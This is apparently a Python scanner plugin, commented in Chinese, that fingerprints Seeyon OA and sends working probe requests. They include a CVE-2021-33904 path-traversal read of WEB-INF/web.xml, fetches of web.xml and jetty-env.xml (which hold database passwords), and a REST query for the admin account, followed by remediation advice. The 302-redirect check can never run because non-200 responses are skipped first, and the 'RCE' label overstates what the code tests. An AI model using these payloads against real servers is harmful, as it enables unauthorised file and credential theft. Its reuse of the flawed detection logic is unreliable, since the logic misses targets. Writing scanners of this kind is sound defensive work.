"""致远OA (Seeyon) 检测 POC

致远OA是国内政府/国企市场占有率最高的协同办公系统。
覆盖多个高危漏洞：
  - CVE-2021-33904: 任意文件读取 (seeyonreport/Rep_Manage_Report)
  - 多处文件上传漏洞 (ajax.do, fileUpload.do 等)
  - 敏感路径泄露 (web.xml, WEB-INF 等)
"""

from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class SeeyonOAPOC(BasePOC):
    tags = ["seeyon", "oa", "java", "rce", "cms"]
    name = "致远OA (Seeyon) RCE"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    FINGERPRINT_PATHS = [
        "/seeyon/",
        "/seeyon/index.jsp",
        "/seeyon/main.do",
        "/seeyon/common/",
        "/seeyon/rest/",
    ]

    VULN_PATHS = [
        # CVE-2021-33904 任意文件读取
        ("/seeyonreport/Rep_Manage_Report?fileId=../../../../webapps/seeyon/WEB-INF/web.xml",
         ["<servlet", "web-app", "seeyon", "version"], "CVE-2021-33904 任意文件读取"),
        # 文件上传检测入口
        ("/seeyon/ajax.do?method=ajaxAction&managerName=formulaManager&managerMethod=validate&arguments=%5B%22test%22%5D",
         ["ajax", "formula", "seeyon"], "ajax.do 接口"),
        # 敏感文件探测
        ("/seeyon/WEB-INF/web.xml", ["<servlet", "web-app"], "WEB-INF/web.xml 暴露"),
        ("/seeyon/WEB-INF/jetty-env.xml", ["jetty", "datasource", "password"], "jetty-env.xml (数据库密码)"),
        # REST API 探测
        ("/seeyon/rest/orgMember/member?loginName=admin", ["member", "loginName", "orgMember"], "REST API 用户查询"),
    ]

    FY_INDICATORS = [
        "seeyon", "Seeyon", "seeyon",
        "/seeyon/", "seeyon/common",
        "A8", "A6", "V5",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        is_seeyon = False
        for fp_path in self.FINGERPRINT_PATHS:
            url = urljoin(target, fp_path)
            resp = await self.http.get(url)
            if not resp:
                continue
            text = resp.get("text", "")
            status = resp.get("status", 0)
            if status != 200:
                continue
            if status in (200, 302, 401) and any(ind.lower() in text.lower() for ind in self.FY_INDICATORS):
                is_seeyon = True
                break
            # 302 到 /seeyon/main.do 也是特征
            if status == 302 and "seeyon" in resp.get("headers", {}).get("Location", "").lower():
                is_seeyon = True
                break

        if not is_seeyon:
            return None

        self.logger.log("  [Seeyon] 检测到致远OA，开始漏洞探测...")
        findings = []

        for path, keywords, desc in self.VULN_PATHS:
            url = urljoin(target, path)
            resp = await self.http.get(url, use_cache=False)
            if not resp:
                continue
            text = resp.get("text", "")
            status = resp.get("status", 0)
            if status == 200 and any(kw.lower() in text.lower() for kw in keywords):
                findings.append({"url": url, "desc": desc, "snippet": text[:400]})

        if findings:
            detail_lines = [f"致远OA 存在 {len(findings)} 处漏洞/敏感暴露："]
            for f in findings:
                detail_lines.append(f"  - {f['url']} → {f['desc']}")

            # CVE-2021-33904 is most critical
            file_read = any("CVE-2021-33904" in f["desc"] for f in findings)
            if file_read:
                detail_lines.append(
                    "\n任意文件读取可导致：\n"
                    "  - 读取 web.xml/WEB-INF 获取数据库密码\n"
                    "  - 读取 /etc/passwd 获取系统用户\n"
                    "  - 读取 *.jsp 源码审计其他漏洞\n"
                    "  - 结合文件上传实现 RCE"
                )

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=target,
                detail="\n".join(detail_lines),
                evidence=findings[0]["snippet"],
                solution=(
                    "1. 升级致远OA到最新安全补丁版本\n"
                    "2. 联系致远官方获取 CVE-2021-33904 等漏洞的修复补丁\n"
                    "3. WAF 拦截路径中包含 ../ 和 WEB-INF 的请求\n"
                    "4. 限制 /seeyonreport/ 等敏感路径的访问权限\n"
                    "5. 审计服务器日志，排查是否有异常文件访问记录"
                ),
            ))
            return True

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}（指纹确认）",
            severity=SEVERITY_HIGH,
            target=target,
            detail="确认目标为致远OA，但未通过无危害探测确认具体漏洞。建议手工验证。",
            evidence="致远OA 指纹已确认",
            solution="确认版本信息后查找对应 CVE，手工验证并升级到最新版本",
        ))
        return True
